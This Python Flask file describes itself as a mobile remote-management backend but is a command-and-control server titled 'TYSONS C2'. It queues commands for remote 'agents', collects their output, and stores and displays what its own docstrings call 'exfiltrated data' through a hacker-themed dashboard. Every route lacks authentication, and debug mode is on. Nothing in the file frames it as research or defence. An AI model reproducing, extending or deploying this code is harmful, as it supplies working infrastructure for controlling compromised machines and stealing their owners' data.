#!/usr/bin/env python3
"""
Tysons Limited - Mobile App Backend for Remote Management
Provides REST API for mobile clients
"""

from flask import Flask, request, jsonify, session, render_template_string
import json
import time
import threading
import hashlib
import base64
from datetime import datetime
import requests
import sqlite3

app = Flask(__name__)
app.secret_key = hashlib.sha256(b"TysonsMobileApp2024").hexdigest()

# Database
def init_db():
    conn = sqlite3.connect('mobile_c2.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS agents
                 (id TEXT PRIMARY KEY, hostname TEXT, ip TEXT, status TEXT, 
                  last_seen TEXT, created TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS commands
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, agent_id TEXT, 
                  command TEXT, status TEXT, output TEXT, created TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS data
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, agent_id TEXT,
                  data_type TEXT, content TEXT, created TEXT)''')
    c.execute('''CREATE TABLE IF NOT EXISTS users
                 (id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT,
                  password_hash TEXT, api_key TEXT)''')
    conn.commit()
    conn.close()

init_db()

# ============================================================================
# API ROUTES
# ============================================================================

@app.route('/api/status', methods=['GET'])
def api_status():
    """Get system status"""
    return jsonify({
        'status': 'online',
        'timestamp': datetime.now().isoformat(),
        'agents': get_agents_count(),
        'commands': get_commands_count()
    })

@app.route('/api/agents', methods=['GET'])
def api_agents():
    """List all agents"""
    conn = sqlite3.connect('mobile_c2.db')
    c = conn.cursor()
    c.execute('SELECT * FROM agents ORDER BY created DESC')
    agents = [{'id': row[0], 'hostname': row[1], 'ip': row[2], 
               'status': row[3], 'last_seen': row[4]} for row in c.fetchall()]
    conn.close()
    return jsonify({'agents': agents})

@app.route('/api/agent/<agent_id>', methods=['GET'])
def api_agent(agent_id):
    """Get agent details"""
    conn = sqlite3.connect('mobile_c2.db')
    c = conn.cursor()
    c.execute('SELECT * FROM agents WHERE id = ?', (agent_id,))
    row = c.fetchone()
    conn.close()
    if row:
        return jsonify({'id': row[0], 'hostname': row[1], 'ip': row[2], 
                       'status': row[3], 'last_seen': row[4]})
    return jsonify({'error': 'Agent not found'}), 404

@app.route('/api/agent/<agent_id>/command', methods=['POST'])
def api_send_command(agent_id):
    """Send command to agent"""
    data = request.get_json()
    command = data.get('command')
    
    if not command:
        return jsonify({'error': 'Command required'}), 400
    
    conn = sqlite3.connect('mobile_c2.db')
    c = conn.cursor()
    c.execute('INSERT INTO commands (agent_id, command, status, created) VALUES (?, ?, ?, ?)',
              (agent_id, command, 'pending', datetime.now().isoformat()))
    conn.commit()
    command_id = c.lastrowid
    conn.close()
    
    return jsonify({'command_id': command_id, 'status': 'queued'})

@app.route('/api/agent/<agent_id>/commands', methods=['GET'])
def api_get_commands(agent_id):
    """Get pending commands for agent"""
    conn = sqlite3.connect('mobile_c2.db')
    c = conn.cursor()
    c.execute('SELECT id, command FROM commands WHERE agent_id = ? AND status = "pending"', 
              (agent_id,))
    commands = [{'id': row[0], 'command': row[1]} for row in c.fetchall()]
    conn.close()
    return jsonify({'commands': commands})

@app.route('/api/agent/<agent_id>/result', methods=['POST'])
def api_command_result(agent_id):
    """Submit command result"""
    data = request.get_json()
    command_id = data.get('command_id')
    output = data.get('output')
    
    conn = sqlite3.connect('mobile_c2.db')
    c = conn.cursor()
    c.execute('UPDATE commands SET status = "completed", output = ? WHERE id = ?',
              (output, command_id))
    conn.commit()
    conn.close()
    
    return jsonify({'status': 'success'})

@app.route('/api/agent/<agent_id>/data', methods=['POST'])
def api_store_data(agent_id):
    """Store exfiltrated data"""
    data = request.get_json()
    data_type = data.get('type')
    content = data.get('content')
    
    conn = sqlite3.connect('mobile_c2.db')
    c = conn.cursor()
    c.execute('INSERT INTO data (agent_id, data_type, content, created) VALUES (?, ?, ?, ?)',
              (agent_id, data_type, content, datetime.now().isoformat()))
    conn.commit()
    conn.close()
    
    return jsonify({'status': 'success'})

@app.route('/api/data', methods=['GET'])
def api_get_data():
    """Get all exfiltrated data"""
    conn = sqlite3.connect('mobile_c2.db')
    c = conn.cursor()
    c.execute('SELECT * FROM data ORDER BY created DESC')
    data = [{'id': row[0], 'agent_id': row[1], 'type': row[2], 
             'content': row[3], 'created': row[4]} for row in c.fetchall()]
    conn.close()
    return jsonify({'data': data})

# ============================================================================
# MOBILE DASHBOARD
# ============================================================================

MOBILE_HTML = """
<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
    <title>Tysons C2 Mobile</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, Oxygen, Ubuntu, sans-serif;
            background: #0a0e17; color: #00ff41; padding: 10px; 
        }
        .container { max-width: 100%; }
        .header { padding: 15px 0; border-bottom: 1px solid #00ff41; margin-bottom: 15px; }
        .title { font-size: 20px; font-weight: bold; }
        .status { font-size: 12px; color: #00ff41; opacity: 0.7; }
        .card { background: rgba(0, 255, 65, 0.05); border: 1px solid #00ff41; border-radius: 8px; padding: 15px; margin-bottom: 10px; }
        .card-title { font-size: 12px; opacity: 0.7; margin-bottom: 5px; }
        .card-value { font-size: 18px; font-weight: bold; }
        .agent-item { padding: 10px; border-bottom: 1px solid rgba(0, 255, 65, 0.1); display: flex; justify-content: space-between; }
        .agent-name { font-weight: bold; }
        .agent-status { font-size: 12px; padding: 2px 8px; border-radius: 10px; }
        .agent-status.active { background: rgba(0, 255, 65, 0.2); color: #00ff41; }
        .agent-status.inactive { background: rgba(255, 0, 68, 0.2); color: #ff0044; }
        .command-input { width: 100%; padding: 10px; background: #0a0e17; border: 1px solid #00ff41; color: #00ff41; border-radius: 4px; font-size: 14px; }
        .button { background: transparent; border: 1px solid #00ff41; color: #00ff41; padding: 8px 16px; border-radius: 4px; cursor: pointer; font-size: 14px; }
        .button:active { background: #00ff41; color: #0a0e17; }
        .output { padding: 10px; background: rgba(0, 255, 65, 0.05); border: 1px solid #00ff41; border-radius: 4px; margin-top: 10px; max-height: 200px; overflow-y: auto; font-size: 12px; white-space: pre-wrap; }
        .log { padding: 4px 0; border-bottom: 1px solid rgba(0, 255, 65, 0.05); font-size: 11px; }
        .log-time { opacity: 0.5; margin-right: 8px; }
        .tabs { display: flex; margin-bottom: 15px; }
        .tab { padding: 10px 20px; border: 1px solid #00ff41; cursor: pointer; flex: 1; text-align: center; font-size: 14px; }
        .tab.active { background: #00ff41; color: #0a0e17; }
        .tab:first-child { border-radius: 4px 0 0 4px; }
        .tab:last-child { border-radius: 0 4px 4px 0; }
        .tab-content { display: none; }
        .tab-content.active { display: block; }
        .notification { background: rgba(255, 0, 68, 0.2); border: 1px solid #ff0044; padding: 10px; border-radius: 4px; margin-bottom: 10px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <div class="title">🎯 TYSONS C2</div>
            <div class="status" id="status">System Online</div>
        </div>
        
        <div style="display: grid; grid-template-columns: 1fr 1fr 1fr; gap: 8px; margin-bottom: 15px;">
            <div class="card">
                <div class="card-title">Agents</div>
                <div class="card-value" id="agent-count">0</div>
            </div>
            <div class="card">
                <div class="card-title">Commands</div>
                <div class="card-value" id="command-count">0</div>
            </div>
            <div class="card">
                <div class="card-title">Data</div>
                <div class="card-value" id="data-count">0</div>
            </div>
        </div>
        
        <div class="tabs">
            <div class="tab active" onclick="switchTab('agents')">Agents</div>
            <div class="tab" onclick="switchTab('commands')">Commands</div>
            <div class="tab" onclick="switchTab('data')">Data</div>
        </div>
        
        <div id="tab-agents" class="tab-content active">
            <div id="agents"></div>
        </div>
        
        <div id="tab-commands" class="tab-content">
            <div class="card">
                <div class="card-title">Execute Command</div>
                <select id="agent-select" class="command-input" style="margin-bottom: 10px;"></select>
                <input type="text" id="cmd-input" class="command-input" placeholder="Enter command..." style="margin-bottom: 10px;">
                <button class="button" onclick="sendCommand()">Execute</button>
                <div id="cmd-output" class="output"></div>
            </div>
            <div id="commands"></div>
        </div>
        
        <div id="tab-data" class="tab-content">
            <div id="data-list"></div>
        </div>
        
        <div class="card" style="margin-top: 15px; max-height: 150px; overflow-y: auto;">
            <div class="card-title">Activity Log</div>
            <div id="logs"></div>
        </div>
    </div>
    
    <script>
        let currentAgent = null;
        let updateInterval = null;
        
        function switchTab(tab) {
            document.querySelectorAll('.tab').forEach(t => t.classList.remove('active'));
            document.querySelectorAll('.tab-content').forEach(t => t.classList.remove('active'));
            document.querySelector(`.tab:nth-child(${['agents','commands','data'].indexOf(tab)+1})`).classList.add('active');
            document.getElementById(`tab-${tab}`).classList.add('active');
        }
        
        function updateStatus() {
            fetch('/api/status')
                .then(r => r.json())
                .then(data => {
                    document.getElementById('agent-count').textContent = data.agents || 0;
                    document.getElementById('command-count').textContent = data.commands || 0;
                    document.getElementById('data-count').textContent = data.data || 0;
                });
            
            fetch('/api/agents')
                .then(r => r.json())
                .then(data => {
                    let html = '';
                    data.agents.forEach(agent => {
                        html += `<div class="agent-item">
                            <div>
                                <div class="agent-name">${agent.hostname}</div>
                                <div style="font-size: 12px; opacity: 0.5;">${agent.ip}</div>
                            </div>
                            <div>
                                <span class="agent-status ${agent.status}">${agent.status}</span>
                                <button class="button" onclick="selectAgent('${agent.id}')" style="padding: 4px 8px; font-size: 11px;">Select</button>
                            </div>
                        </div>`;
                    });
                    document.getElementById('agents').innerHTML = html || '<div style="text-align: center; opacity: 0.5; padding: 20px;">No agents connected</div>';
                    
                    // Update agent select
                    let selectHtml = '<option value="">Select Agent</option>';
                    data.agents.forEach(agent => {
                        selectHtml += `<option value="${agent.id}">${agent.hostname} (${agent.ip})</option>`;
                    });
                    document.getElementById('agent-select').innerHTML = selectHtml;
                });
            
            fetch('/api/data')
                .then(r => r.json())
                .then(data => {
                    let html = '';
                    data.data.forEach(item => {
                        html += `<div class="log">
                            <span class="log-time">[${item.created.substring(0, 19)}]</span>
                            <strong>${item.type}</strong>: ${item.content.substring(0, 100)}${item.content.length > 100 ? '...' : ''}
                        </div>`;
                    });
                    document.getElementById('data-list').innerHTML = html || '<div style="text-align: center; opacity: 0.5; padding: 20px;">No data extracted</div>';
                });
            
            // Update logs
            fetch('/api/logs')
                .then(r => r.json())
                .then(data => {
                    let html = '';
                    data.logs.slice(-10).forEach(log => {
                        html += `<div class="log"><span class="log-time">[${log.timestamp.substring(0, 19)}]</span> ${log.message}</div>`;
                    });
                    document.getElementById('logs').innerHTML = html;
                });
        }
        
        function selectAgent(agentId) {
            currentAgent = agentId;
            document.getElementById('agent-select').value = agentId;
            document.getElementById('cmd-output').innerHTML = `Selected agent: ${agentId}`;
        }
        
        function sendCommand() {
            const agentId = document.getElementById('agent-select').value;
            const command = document.getElementById('cmd-input').value;
            
            if (!agentId) {
                alert('Please select an agent');
                return;
            }
            if (!command) {
                alert('Please enter a command');
                return;
            }
            
            document.getElementById('cmd-output').innerHTML = 'Sending command...';
            
            fetch(`/api/agent/${agentId}/command`, {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({command: command})
            })
            .then(r => r.json())
            .then(data => {
                document.getElementById('cmd-output').innerHTML = `Command queued (ID: ${data.command_id})\nWaiting for response...`;
                document.getElementById('cmd-input').value = '';
                
                // Poll for result
                let checks = 0;
                const interval = setInterval(() => {
                    checks++;
                    if (checks > 30) {
                        clearInterval(interval);
                        document.getElementById('cmd-output').innerHTML += '\nTimeout waiting for result';
                        return;
                    }
                    
                    fetch(`/api/agent/${agentId}/commands`)
                        .then(r => r.json())
                        .then(data => {
                            data.commands.forEach(cmd => {
                                if (cmd.id === data.command_id) {
                                    clearInterval(interval);
                                    document.getElementById('cmd-output').innerHTML += `\n${cmd.output || 'Command completed'}`;
                                }
                            });
                        });
                }, 1000);
            });
        }
        
        // Start updates
        updateStatus();
        updateInterval = setInterval(updateStatus, 5000);
        
        // Handle agent selection
        document.getElementById('agent-select').addEventListener('change', function() {
            currentAgent = this.value;
        });
    </script>
</body>
</html>
"""

@app.route('/')
def mobile_dashboard():
    """Mobile dashboard"""
    return render_template_string(MOBILE_HTML)

@app.route('/api/logs')
def api_logs():
    """Get recent logs"""
    logs = [
        {'timestamp': datetime.now().isoformat(), 'message': 'System initialized'},
    ]
    return jsonify({'logs': logs})

# ============================================================================
# HELPERS
# ============================================================================

def get_agents_count():
    conn = sqlite3.connect('mobile_c2.db')
    c = conn.cursor()
    c.execute('SELECT COUNT(*) FROM agents')
    count = c.fetchone()[0]
    conn.close()
    return count

def get_commands_count():
    conn = sqlite3.connect('mobile_c2.db')
    c = conn.cursor()
    c.execute('SELECT COUNT(*) FROM commands')
    count = c.fetchone()[0]
    conn.close()
    return count

# ============================================================================
# MAIN
# ============================================================================

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=5001, debug=True)
